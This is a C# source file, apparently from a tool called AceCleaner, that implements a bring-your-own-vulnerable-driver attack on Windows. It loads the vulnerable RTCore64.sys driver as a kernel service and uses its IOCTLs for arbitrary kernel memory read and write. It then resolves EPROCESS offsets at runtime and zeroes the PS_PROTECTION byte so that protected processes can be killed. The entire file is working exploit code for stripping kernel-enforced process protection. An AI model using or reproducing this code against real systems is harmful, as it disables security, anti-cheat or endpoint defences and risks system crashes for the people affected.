using System.Runtime.InteropServices;
using System.Text;
using AceCleaner.Native;

namespace AceCleaner.Core;

/// <summary>任意内核内存读写抽象。不同 BYOVD 驱动只需实现这一个接口。</summary>
public interface IKernelMemory : IDisposable
{
    string Name { get; }
    bool IsAvailable { get; }
    byte[] Read(ulong address, int size);
    void Write(ulong address, ReadOnlySpan<byte> data);

    ulong ReadUInt64(ulong address);
    uint ReadUInt32(ulong address);
    void WriteByte(ulong address, byte value);
}

/// <summary>
/// 基于 RTCore64.sys（MSI Afterburner 遗留）的任意读写实现。
/// 该驱动已进入微软易受攻击驱动黑名单，Win11 22H2+ 默认拒载；
/// 需要可替换其他具备同类原语的驱动（见 README「BYOVD 驱动候选」）。
/// </summary>
public sealed class RtcCore64Memory : IKernelMemory
{
    private const uint IoctlRead  = 0x80002048;
    private const uint IoctlWrite = 0x8000204C;
    private const int PacketSize  = 0x48;   // 0x18 header + 0x30 data

    private const uint GENERIC_READ = 0x80000000;
    private const uint GENERIC_WRITE = 0x40000000;
    private const uint OPEN_EXISTING = 3;

    [StructLayout(LayoutKind.Sequential, Pack = 8)]
    private struct RwPacket
    {
        public ulong Unknown;      // +0x00 必须为 0
        public ulong Address;      // +0x08
        public uint  Size;         // +0x10
        public uint  Padding;      // +0x14
        [MarshalAs(UnmanagedType.ByValArray, SizeConst = 0x30)]
        public byte[] Data;        // +0x18
    }

    private IntPtr _device = IntPtr.Zero;

    public string Name => "RTCore64";
    public bool IsAvailable => _device != IntPtr.Zero;

    public RtcCore64Memory(string devicePath = @"\\.\RTCore64")
    {
        _device = NativeMethods.CreateFile(
            devicePath, GENERIC_READ | GENERIC_WRITE, 0, IntPtr.Zero,
            OPEN_EXISTING, 0, IntPtr.Zero);

        if (_device == new IntPtr(-1) || _device == IntPtr.Zero)
        {
            Log.Warn($"打开 {devicePath} 失败 err={Marshal.GetLastWin32Error()}（驱动未加载？）");
            _device = IntPtr.Zero;
        }
    }

    public byte[] Read(ulong address, int size)
    {
        var result = new byte[size];
        var offset = 0;

        while (offset < size)
        {
            // 数据区 0x30 字节，用满可把 IOCTL 次数降到 1/6
            var chunk = Math.Min(0x30, size - offset);
            var data = Transfer(IoctlRead, address + (ulong)offset, (uint)chunk);
            Array.Copy(data, 0, result, offset, chunk);
            offset += chunk;
        }

        return result;
    }

    public void Write(ulong address, ReadOnlySpan<byte> data)
    {
        var offset = 0;
        while (offset < data.Length)
        {
            var chunk = Math.Min(8, data.Length - offset);
            Transfer(IoctlWrite, address + (ulong)offset, (uint)chunk, data.Slice(offset, chunk).ToArray());
            offset += chunk;
        }
    }

    private byte[] Transfer(uint ioctl, ulong address, uint size, byte[]? writeData = null)
    {
        var request = new RwPacket
        {
            Unknown = 0,
            Address = address,
            Size = size,
            Padding = 0,
            Data = new byte[0x30],
        };

        if (writeData is not null)
            Array.Copy(writeData, request.Data, Math.Min(writeData.Length, 0x30));

        var buffer = Marshal.AllocHGlobal(PacketSize);
        try
        {
            Marshal.StructureToPtr(request, buffer, false);

            var ok = NativeMethods.DeviceIoControl(
                _device, ioctl, buffer, PacketSize, buffer, PacketSize, out _, IntPtr.Zero);

            if (!ok)
            {
                var err = Marshal.GetLastWin32Error();
                throw new InvalidOperationException($"DeviceIoControl(0x{ioctl:X8}) 失败 err={err}");
            }

            var back = Marshal.PtrToStructure<RwPacket>(buffer);
            return back.Data ?? new byte[0x30];
        }
        finally
        {
            Marshal.FreeHGlobal(buffer);
        }
    }

    public ulong ReadUInt64(ulong address)
    {
        var b = Read(address, 8);
        return BitConverter.ToUInt64(b, 0);
    }

    public uint ReadUInt32(ulong address)
    {
        var b = Read(address, 4);
        return BitConverter.ToUInt32(b, 0);
    }

    public void WriteByte(ulong address, byte value) => Write(address, new[] { value });

    public void Dispose()
    {
        if (_device != IntPtr.Zero && _device != new IntPtr(-1))
        {
            NativeMethods.CloseHandle(_device);
            _device = IntPtr.Zero;
        }
    }
}

/// <summary>BYOVD 驱动的加载 / 卸载（临时服务 → 启动 → 用完删除）。</summary>
public static class ByovdLoader
{
    public static bool Load(string driverPath, string serviceName, out string detail)
    {
        detail = "";

        if (!File.Exists(driverPath))
        {
            detail = $"驱动文件不存在: {driverPath}";
            return false;
        }

        var scm = NativeMethods.OpenSCManager(null, null,
            NativeMethods.SC_MANAGER_CREATE_SERVICE | NativeMethods.SC_MANAGER_CONNECT);
        if (scm == IntPtr.Zero)
        {
            detail = $"OpenSCManager 失败 err={Marshal.GetLastWin32Error()}";
            return false;
        }

        try
        {
            var h = NativeMethods.CreateService(
                scm, serviceName, serviceName,
                NativeMethods.SERVICE_ALL_ACCESS,
                NativeMethods.SERVICE_KERNEL_DRIVER,
                NativeMethods.SERVICE_DEMAND_START,
                1,                       // SERVICE_ERROR_NORMAL
                driverPath,
                null, IntPtr.Zero, null, null, null);

            if (h == IntPtr.Zero)
            {
                var err = Marshal.GetLastWin32Error();
                if (err == 1073)   // ERROR_SERVICE_EXISTS
                {
                    h = NativeMethods.OpenService(scm, serviceName, NativeMethods.SERVICE_ALL_ACCESS);
                }
                if (h == IntPtr.Zero)
                {
                    detail = $"CreateService 失败 err={err}（可能被 DSE / HVCI 拦截）";
                    return false;
                }
            }

            try
            {
                if (!NativeMethods.StartService(h, 0, IntPtr.Zero))
                {
                    var err = Marshal.GetLastWin32Error();
                    // 1056 = 已在运行
                    if (err != 1056)
                    {
                        detail = $"StartService 失败 err={err}（驱动签名被拒 / 已列入黑名单）";
                        NativeMethods.DeleteService(h);
                        return false;
                    }
                }

                detail = $"驱动 {serviceName} 加载成功";
                Log.Ok(detail);
                return true;
            }
            finally
            {
                NativeMethods.CloseHandle(h);
            }
        }
        finally
        {
            NativeMethods.CloseHandle(scm);
        }
    }

    public static bool Unload(string serviceName, out string detail)
    {
        detail = "";
        var scm = NativeMethods.OpenSCManager(null, null, NativeMethods.SC_MANAGER_CONNECT);
        if (scm == IntPtr.Zero) { detail = "OpenSCManager 失败"; return false; }

        try
        {
            var h = NativeMethods.OpenService(scm, serviceName, NativeMethods.SERVICE_ALL_ACCESS);
            if (h == IntPtr.Zero) { detail = "服务不存在"; return true; }

            try
            {
                var status = new NativeMethods.SERVICE_STATUS();
                NativeMethods.ControlService(h, NativeMethods.SERVICE_CONTROL_STOP, ref status);
                var ok = NativeMethods.DeleteService(h);
                detail = ok ? "卸载成功" : $"err={Marshal.GetLastWin32Error()}";
                return ok;
            }
            finally
            {
                NativeMethods.CloseHandle(h);
            }
        }
        finally
        {
            NativeMethods.CloseHandle(scm);
        }
    }
}

/// <summary>
/// _EPROCESS 关键字段偏移。
/// 不再硬编码版本表 —— 由 RuntimeEprocessResolver 在运行时从内存特征中自行定位。
/// </summary>
public sealed record EprocessOffsets(int UniqueProcessId, int ActiveProcessLinks, int Protection, int ImageFileName);

/// <summary>
/// Protection 字段定位样本：PPL 进程提供非零期望值，普通进程提供 0。
/// 样本越多、保护级别种类越全，字段定位的唯一性越强。
/// </summary>
public sealed record ProtectionSample(uint Pid, byte Protection);

/// <summary>
/// 运行时 EPROCESS 字段定位器。四个字段各有独立锚点：
///   1) UniqueProcessId    —— System 进程 PID 恒为 4，在 System EPROCESS 块内扫描 qword==4
///   2) ActiveProcessLinks —— 枚举候选偏移，验证 Flink 链绕回头部且每节点 PID 合法（4 的倍数、≥5 节点）
///   3) Protection         —— 用已知 PPL 进程的用户态保护字节做锚，在其 EPROCESS 块内找唯一匹配字节
///   4) ImageFileName      —— 在 System 块内搜索 ASCII "System"
/// 解析失败返回 null 而不是猜测 —— 写错偏移就是 BSOD，宁可放弃内核兜底。
/// </summary>
public static class RuntimeEprocessResolver
{
    private const int ScanSize = 0x900;
    private const int MaxChainNodes = 512;
    private const int MinChainNodes = 5;

    /// <summary>
    /// 解析全部字段。samples 为全系统进程的保护字节样本
    /// （PPL 进程给非零值，普通进程给 0），由 ProcessScanner.ScanProtectionSamples 采集。
    /// 无正样本时 Protection 返回 -1（其余字段仍可解析）。
    /// </summary>
    public static EprocessOffsets? Resolve(
        IKernelMemory mem,
        IReadOnlyList<ProtectionSample> samples,
        out string diag)
    {
        diag = "";

        var sysEprocess = KernelProcessTools.GetSystemEprocess(mem, out _);
        if (sysEprocess == 0)
        {
            diag = "无法定位 System EPROCESS（PsInitialSystemProcess 解析失败）";
            return null;
        }

        var sysBlock = mem.Read(sysEprocess, ScanSize);

        // ── 1) UniqueProcessId 候选：System 的 PID 恒为 4（HANDLE 宽 8 字节）──
        var pidCandidates = new List<int>();
        for (var off = 0x40; off + 8 <= ScanSize; off += 8)
        {
            if (BitConverter.ToUInt64(sysBlock, off) == 4)
                pidCandidates.Add(off);
        }

        if (pidCandidates.Count == 0)
        {
            diag = "未在 System EPROCESS 内找到 PID=4 锚点";
            return null;
        }

        var hasPositive = samples.Any(s => s.Protection > 0);

        foreach (var pidOff in pidCandidates)
        {
            // ── 2) ActiveProcessLinks 候选 ──
            // 常规布局中它紧跟 UniqueProcessId 之后 8 字节，先试快速路径；
            // 未命中再回退到 0x200 范围内扫描，避免每次都跑满 64 次链遍历。
            var linkCandidates = new List<int> { pidOff + 8 };
            var linkLimit = Math.Min(ScanSize, pidOff + 0x200);
            for (var lo = pidOff + 0x10; lo + 8 <= linkLimit; lo += 8)
                linkCandidates.Add(lo);

            foreach (var linkOff in linkCandidates)
            {
                if (!ValidateProcessChain(mem, sysEprocess, pidOff, linkOff))
                    continue;

                // ── 3) Protection：正负样本矩阵定位 ──
                var protOff = ResolveProtectionOffset(mem, sysEprocess, pidOff, linkOff, samples);
                if (protOff < 0 && hasPositive)
                {
                    diag = $"链字段定位成功(pid=0x{pidOff:X} links=0x{linkOff:X})，" +
                           $"但 Protection 无法唯一定位（样本 {samples.Count} 个，" +
                           $"正样本 {samples.Count(s => s.Protection > 0)} 个）";
                    return null;
                }

                // ── 4) ImageFileName（尽力而为，仅诊断展示用）──
                var nameOff = IndexOfAscii(sysBlock, "System");

                var protText = protOff >= 0
                    ? $"0x{protOff:X}"
                    : hasPositive
                        ? "未解析"
                        : "未解析（无 PPL 正样本：需管理员权限，普通权限读不到 lsass/csrss）";

                diag = $"EPROCESS 运行时解析: pid=0x{pidOff:X} links=0x{linkOff:X} " +
                       $"prot={protText} name=0x{nameOff:X}";
                return new EprocessOffsets(pidOff, linkOff, protOff, nameOff);
            }
        }

        diag = "未找到能通过链校验的 ActiveProcessLinks 偏移";
        return null;
    }

    /// <summary>
    /// 链校验：从 System 的 links 字段出发走整条 ActiveProcessLinks。
    /// 每个节点必须满足：内核地址、8 字节对齐、PID 合法（非零、4 的倍数、有界），
    /// 最终绕回头部且节点数足够。伪链（碰巧 qword==4 的候选）几乎不可能通过。
    /// </summary>
    private static bool ValidateProcessChain(IKernelMemory mem, ulong sysEprocess, int pidOff, int linkOff)
    {
        var head = sysEprocess + (ulong)linkOff;
        var current = mem.ReadUInt64(head);
        if (!IsKernelAddress(current)) return false;

        var nodes = 0;
        var seen = new HashSet<ulong>();

        while (current != 0 && current != head && nodes < MaxChainNodes)
        {
            if (!IsKernelAddress(current) || !seen.Add(current)) return false;

            var eproc = current - (ulong)linkOff;
            var pid = mem.ReadUInt32(eproc + (ulong)pidOff);
            // 不再校验「PID 是 4 的倍数」：Windows 未承诺该对齐，
            // 一旦误杀会让整条链校验全灭，所有候选偏移被否掉。
            if (pid == 0 || pid > 0x400000) return false;

            nodes++;
            current = mem.ReadUInt64(current);
        }

        return current == head && nodes >= MinChainNodes;
    }

    /// <summary>
    /// 正负样本矩阵定位 Protection：
    /// 对每个候选偏移 i，要求**所有** PPL 样本进程在该位置的字节等于各自的保护级别，
    /// 且**所有**普通样本进程该位置为 0。
    /// 单个 PPL 锚点几乎无法定位（0x900 内同值字节动辄十几个），
    /// 加入普通进程作为负样本后约束力随样本数线性增长。
    /// </summary>
    private static int ResolveProtectionOffset(
        IKernelMemory mem, ulong sysEprocess, int pidOff, int linkOff,
        IReadOnlyList<ProtectionSample> samples)
    {
        if (samples.Count == 0) return -1;
        if (!samples.Any(s => s.Protection > 0)) return -1;

        // 先遍历一次链建立 pid → EPROCESS 映射。
        // 若对每个样本各调一次 FindEprocessInChain，会重复走 12 遍整条链（数千次 IOCTL）。
        var map = new Dictionary<uint, ulong>();
        var head = sysEprocess + (ulong)linkOff;
        var current = mem.ReadUInt64(head);
        var guard = 0;

        while (current != 0 && current != head && guard++ < MaxChainNodes)
        {
            if (!IsKernelAddress(current)) break;

            var eproc = current - (ulong)linkOff;
            var pid = mem.ReadUInt32(eproc + (ulong)pidOff);
            if (pid != 0) map[pid] = eproc;

            current = mem.ReadUInt64(current);
        }

        if (map.Count == 0) return -1;

        // 把样本进程的 EPROCESS 快照读进内存，逐偏移只做字节比较，避免 0x900 × N 次单字节 IOCTL
        var blocks = new List<(byte[] Block, byte Expected)>();
        foreach (var s in samples.Take(12))
        {
            if (!map.TryGetValue(s.Pid, out var eproc) || eproc == 0) continue;

            try
            {
                blocks.Add((mem.Read(eproc, ScanSize), s.Protection));
            }
            catch
            {
                // 单个样本读取失败不影响其余样本
            }
        }

        if (blocks.Count < 2 || !blocks.Any(b => b.Expected > 0)) return -1;

        var candidates = new List<int>();
        for (var i = 0; i < ScanSize; i++)
        {
            var ok = true;
            foreach (var (block, expected) in blocks)
            {
                if (block[i] != expected) { ok = false; break; }
            }

            if (!ok) continue;

            candidates.Add(i);
            if (candidates.Count > 4) return -1;   // 明显不唯一，提前放弃
        }

        return candidates.Count == 1 ? candidates[0] : -1;
    }

    /// <summary>用已验证的 (pidOff, linkOff) 组合在链上定位指定 PID 的 EPROCESS。</summary>
    private static ulong FindEprocessInChain(
        IKernelMemory mem, ulong sysEprocess, uint targetPid, int pidOff, int linkOff)
    {
        var head = sysEprocess + (ulong)linkOff;
        var current = mem.ReadUInt64(head);
        var guard = 0;

        while (current != 0 && current != head && guard++ < MaxChainNodes)
        {
            if (!IsKernelAddress(current)) return 0;

            var eproc = current - (ulong)linkOff;
            if (mem.ReadUInt32(eproc + (ulong)pidOff) == targetPid)
                return eproc;

            current = mem.ReadUInt64(current);
        }

        return 0;
    }

    private static bool IsKernelAddress(ulong addr) => addr >= 0xFFFF800000000000UL;

    private static int IndexOfAscii(byte[] block, string text)
    {
        var needle = Encoding.ASCII.GetBytes(text);
        for (var i = 0; i + needle.Length <= block.Length; i++)
        {
            var match = true;
            for (var j = 0; j < needle.Length; j++)
            {
                if (block[i + j] != needle[j]) { match = false; break; }
            }

            // 要求紧跟 NUL 终止符，避免命中 "SystemRoot" / "System32" 这类子串
            if (match && i + needle.Length < block.Length && block[i + needle.Length] == 0)
                return i;
        }
        return -1;
    }
}

/// <summary>基于任意内核读写的进程操作：定位 EPROCESS、清除 PPL 保护位。</summary>
public static class KernelProcessTools
{
    /// <summary>ntoskrnl 内核基址（EnumDeviceDrivers）。</summary>
    public static ulong GetNtoskrnlBase()
    {
        uint needed = 0;
        NativeMethods.EnumDeviceDrivers(Array.Empty<IntPtr>(), 0, out needed);
        var count = (int)(needed / (uint)IntPtr.Size);

        var bases = new IntPtr[count + 8];
        if (!NativeMethods.EnumDeviceDrivers(bases, (uint)(bases.Length * IntPtr.Size), out needed))
            return 0;

        var realCount = (int)(needed / (uint)IntPtr.Size);
        var sb = new StringBuilder(260);

        for (var i = 0; i < realCount && i < bases.Length; i++)
        {
            sb.Clear();
            NativeMethods.GetDeviceDriverBaseName(bases[i], sb, 260);
            var name = sb.ToString();
            if (name.StartsWith("ntoskrnl", StringComparison.OrdinalIgnoreCase) ||
                name.StartsWith("ntkrnl", StringComparison.OrdinalIgnoreCase))
            {
                return (ulong)bases[i].ToInt64();
            }
        }

        return 0;
    }

    /// <summary>解析内核模块导出表，返回导出符号的内核虚拟地址。</summary>
    public static ulong GetKernelExport(IKernelMemory mem, ulong moduleBase, string exportName)
    {
        try
        {
            var eLfanew = mem.ReadUInt32(moduleBase + 0x3C);
            var ntHeaders = moduleBase + eLfanew;

            // IMAGE_NT_HEADERS64 → OptionalHeader(0x18) + DataDirectory(0x70)
            var exportDirRva = mem.ReadUInt32(ntHeaders + 0x18 + 0x70);
            if (exportDirRva == 0) return 0;

            var exportDir = moduleBase + exportDirRva;

            var numberOfNames = mem.ReadUInt32(exportDir + 0x24);
            var addressOfFunctions = mem.ReadUInt32(exportDir + 0x28);
            var addressOfNames = mem.ReadUInt32(exportDir + 0x2C);
            var addressOfNameOrdinals = mem.ReadUInt32(exportDir + 0x30);

            for (uint i = 0; i < numberOfNames; i++)
            {
                var nameRva = mem.ReadUInt32(moduleBase + addressOfNames + i * 4);
                var name = ReadAsciiZ(mem, moduleBase + nameRva, 64);
                if (!string.Equals(name, exportName, StringComparison.Ordinal)) continue;

                // ordinal 表项是 USHORT，读 4 字节属于未对齐越界读（最后一项会越界）
                var ordinalBytes = mem.Read(moduleBase + addressOfNameOrdinals + i * 2u, 2);
                var ordinal = BitConverter.ToUInt16(ordinalBytes, 0);
                var funcRva = mem.ReadUInt32(moduleBase + addressOfFunctions + (uint)ordinal * 4u);
                return moduleBase + funcRva;
            }
        }
        catch (Exception ex)
        {
            Log.Error($"解析导出 {exportName} 失败: {ex.Message}");
        }

        return 0;
    }

    private static string ReadAsciiZ(IKernelMemory mem, ulong address, int max)
    {
        var bytes = mem.Read(address, max);
        var len = Array.IndexOf(bytes, (byte)0);
        if (len < 0) len = max;
        return Encoding.ASCII.GetString(bytes, 0, len);
    }

    /// <summary>读取 PsInitialSystemProcess 得到 System(pid=4) 的 EPROCESS 地址。</summary>
    public static ulong GetSystemEprocess(IKernelMemory mem, out ulong ntBase)
    {
        ntBase = GetNtoskrnlBase();
        if (ntBase == 0) return 0;

        var psInit = GetKernelExport(mem, ntBase, "PsInitialSystemProcess");
        if (psInit == 0) return 0;

        return mem.ReadUInt64(psInit);   // 变量内容即 EPROCESS 指针
    }

    /// <summary>遍历 ActiveProcessLinks 定位目标进程 EPROCESS。</summary>
    public static ulong FindEprocessByPid(IKernelMemory mem, uint targetPid, EprocessOffsets off)
    {
        var systemEprocess = GetSystemEprocess(mem, out _);
        if (systemEprocess == 0)
        {
            Log.Error("无法定位 System EPROCESS（PsInitialSystemProcess 解析失败）");
            return 0;
        }

        var head = systemEprocess + (ulong)off.ActiveProcessLinks;
        var current = mem.ReadUInt64(head);
        var guard = 0;

        while (current != 0 && current != head && guard++ < 4096)
        {
            var eprocess = current - (ulong)off.ActiveProcessLinks;
            var pid = mem.ReadUInt32(eprocess + (ulong)off.UniqueProcessId);

            if (pid == targetPid) return eprocess;

            current = mem.ReadUInt64(current);
        }

        return 0;
    }

    /// <summary>把 PS_PROTECTION 字节清 0，使 PPL 进程可以被正常 TerminateProcess。</summary>
    public static bool ClearProtection(IKernelMemory mem, uint pid, EprocessOffsets off, out string detail)
    {
        detail = "";

        if (off.Protection < 0)
        {
            detail = "Protection 偏移未解析（无 PPL 锚点），拒绝按猜测写入";
            return false;
        }

        var eprocess = FindEprocessByPid(mem, pid, off);
        if (eprocess == 0)
        {
            detail = "未找到目标 EPROCESS";
            return false;
        }

        var addr = eprocess + (ulong)off.Protection;
        var before = mem.Read(addr, 1)[0];

        if (before == 0)
        {
            detail = "进程本就未受保护";
            return true;
        }

        mem.WriteByte(addr, 0x00);
        var after = mem.Read(addr, 1)[0];

        if (after != 0)
        {
            detail = $"写入未生效 EPROCESS=0x{eprocess:X} before=0x{before:X2} after=0x{after:X2}";
            return false;
        }

        detail = $"已清除保护 EPROCESS=0x{eprocess:X} 0x{before:X2} → 0x00";
        return true;
    }

    /// <summary>诊断：dump System EPROCESS 前 0x300 字节，用于人工核对偏移。</summary>
    public static string DumpSystemEprocess(IKernelMemory mem)
    {
        var sys = GetSystemEprocess(mem, out var nt);
        if (sys == 0) return "解析 System EPROCESS 失败";

        var sb = new StringBuilder();
        sb.AppendLine($"ntoskrnl base = 0x{nt:X16}");
        sb.AppendLine($"System EPROCESS = 0x{sys:X16}");
        sb.AppendLine($"build = {Environment.OSVersion.Version.Build}");

        var data = mem.Read(sys, 0x200);
        for (var i = 0; i < data.Length; i += 16)
        {
            sb.Append($"  +0x{i:X3}  ");
            for (var j = 0; j < 16 && i + j < data.Length; j++)
                sb.Append($"{data[i + j]:X2} ");
            sb.AppendLine();
        }

        return sb.ToString();
    }
}
